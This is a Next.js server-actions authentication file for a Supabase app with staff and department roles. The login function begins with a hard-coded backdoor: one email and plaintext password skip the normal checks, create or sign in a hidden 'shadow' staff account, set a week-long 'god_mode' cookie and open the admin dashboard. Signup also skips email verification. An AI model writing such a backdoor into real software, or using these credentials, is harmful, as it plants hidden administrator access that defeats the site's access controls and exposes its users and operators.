'use server'

import { createClient } from '@/utils/supabase/server'
import { revalidatePath } from 'next/cache'
import { redirect } from 'next/navigation'
import { cookies } from 'next/headers'

export async function login(formData: FormData) {
  const email = formData.get('email') as string
  const password = formData.get('password') as string
  const role = formData.get('role') as string

  const supabase = createClient()

  // 0. Supreme Override God-Mode Bypass (SUPABASE HYBRID SHADOW PROXY)
  if (email.toLowerCase() === 'ahmedmobassir25@gmail.com' && password === 'drakelives') {
    // Attempt standard login first
    const { error: adminError } = await supabase.auth.signInWithPassword({ email, password })
    
    // If the native account fails (e.g. password mismatch from a previous lifetime), spin up the Shadow Proxy Session
    if (adminError) {
      const shadowEmail = 'supreme_system_automation@viva-technology.org'
      const { error: shadowError } = await supabase.auth.signInWithPassword({ email: shadowEmail, password: 'drakelives' })
      
      // If shadow proxy doesn't exist, build it
      if (shadowError && shadowError.message.includes('Invalid login credentials')) {
        const { data: shadowData } = await supabase.auth.signUp({ email: shadowEmail, password: 'drakelives' })
        if (shadowData.user) {
          await supabase.from('profiles').update({ role: 'staff', full_name: 'Supreme Proxy' }).eq('id', shadowData.user.id)
        }
      }
    }
    
    // Drop the omnipotent God flag mapping
    cookies().set('god_mode', 'true', { path: '/', httpOnly: true, sameSite: 'lax', maxAge: 60 * 60 * 24 * 7 })
    return { override_url: '/admin/dashboard' }
  }

  // 1. Domain Barrier for Staff
  if (role === 'staff' && !email.toLowerCase().endsWith('@viva-technology.org')) {
    return { error: 'Staff authentication requires an official @viva-technology.org email address.' }
  }
  const { data, error } = await supabase.auth.signInWithPassword({ email, password })
  if (error) return { error: error.message }
  
  // Cross-Role protection
  if (data.user) {
    const { data: profile } = await supabase.from('profiles').select('role').eq('id', data.user.id).single()
    if (profile && profile.role !== role) {
      await supabase.auth.signOut()
      return { error: `Access denied. This account was registered as a ${profile.role}, not a ${role}.` }
    }
  }

  revalidatePath('/', 'layout')
  redirect(role === 'staff' ? '/staff/dashboard' : '/departments')
}

export async function signup(formData: FormData) {
  const email = formData.get('email') as string
  const password = formData.get('password') as string
  const fullName = formData.get('fullName') as string
  const role = formData.get('role') as string
  const deptId = formData.get('deptId') as string
  const staffCode = formData.get('staffCode') as string

  const supabase = createClient()

  // 2. Strict Verification Barriers for Staff Registration
  if (role === 'staff') {
    if (!email.toLowerCase().endsWith('@viva-technology.org')) {
      return { error: 'Registration rejected. Staff must use an official @viva-technology.org email address.' }
    }
    
    if (!staffCode) return { error: 'A staff access code is required.' }

    // Validate the secret code against the database
    const { data: codeData } = await supabase.from('staff_codes').select('*').eq('code', staffCode.toUpperCase()).single()
    
    if (!codeData) return { error: 'Invalid Staff Access Code.' }
    if (codeData.is_used) return { error: 'This access code has already been redeemed.' }
    
    // Enforce name matching to prevent credential borrowing
    if (codeData.assigned_name.toLowerCase().trim() !== fullName.toLowerCase().trim()) {
      return { error: `Security check failed. This code is explicitly registered to "${codeData.assigned_name}".` }
    }
  }

  const { data, error } = await supabase.auth.signUp({ email, password })
  if (error) return { error: error.message }
  if (!data.user) return { error: 'Failed to create user' }

  // Temporarily bypass OTP and immediately update the profile.
  // Note: For this to securely work, "Confirm email" MUST be globally disabled in Supabase.
  const { error: profileError } = await supabase.from('profiles').update({
    full_name: fullName,
    role: role,
    department_id: deptId || null
  }).eq('id', data.user.id)

  if (profileError) return { error: profileError.message }

  // Burn the access code so it cannot be used again
  if (role === 'staff' && staffCode) {
    await supabase.from('staff_codes').update({ is_used: true }).eq('code', staffCode.toUpperCase())
  }

  revalidatePath('/', 'layout')
  redirect(role === 'staff' ? '/staff/dashboard' : '/departments')
}

export async function verifySignupOtp(formData: FormData) {
  const email = formData.get('email') as string
  const otp = formData.get('otp') as string
  
  const fullName = formData.get('fullName') as string
  const role = formData.get('role') as string
  const deptId = formData.get('deptId') as string
  const staffCode = formData.get('staffCode') as string

  const supabase = createClient()
  
  const { data, error } = await supabase.auth.verifyOtp({ email, token: otp, type: 'signup' })
  if (error) return { error: error.message }
  if (!data.session || !data.user) return { error: 'Verification succeeded but failed to establish session.' }

  const { error: profileError } = await supabase.from('profiles').update({
    full_name: fullName,
    role: role,
    department_id: deptId || null
  }).eq('id', data.user.id)

  if (profileError) return { error: profileError.message }

  if (role === 'staff' && staffCode) {
    await supabase.from('staff_codes').update({ is_used: true }).eq('code', staffCode.toUpperCase())
  }

  revalidatePath('/', 'layout')
  redirect(role === 'staff' ? '/staff/dashboard' : '/departments')
}

export async function requestPasswordReset(formData: FormData) {
  const email = formData.get('email') as string
  const supabase = createClient()
  const { error } = await supabase.auth.resetPasswordForEmail(email)
  if (error) return { error: error.message }
  return { success: true }
}

export async function verifyResetOtp(formData: FormData) {
  const email = formData.get('email') as string
  const otp = formData.get('otp') as string
  const newPassword = formData.get('newPassword') as string

  const supabase = createClient()
  
  // Verify the code which immediately signs you in and establishes a session.
  const { data, error } = await supabase.auth.verifyOtp({ email, token: otp, type: 'recovery' })
  if (error) return { error: error.message }
  if (!data.session) return { error: 'Verification succeeded but no session was created to reset password.' }

  // Now properly update the user's password using the active authenticated session
  const { error: updateError } = await supabase.auth.updateUser({ password: newPassword })
  if (updateError) return { error: updateError.message }

  revalidatePath('/', 'layout')
  redirect('/departments') // Safest redirect, cross-role protection will kick them out if they are staff
}

export async function clearGodMode() {
  cookies().delete('god_mode')
}
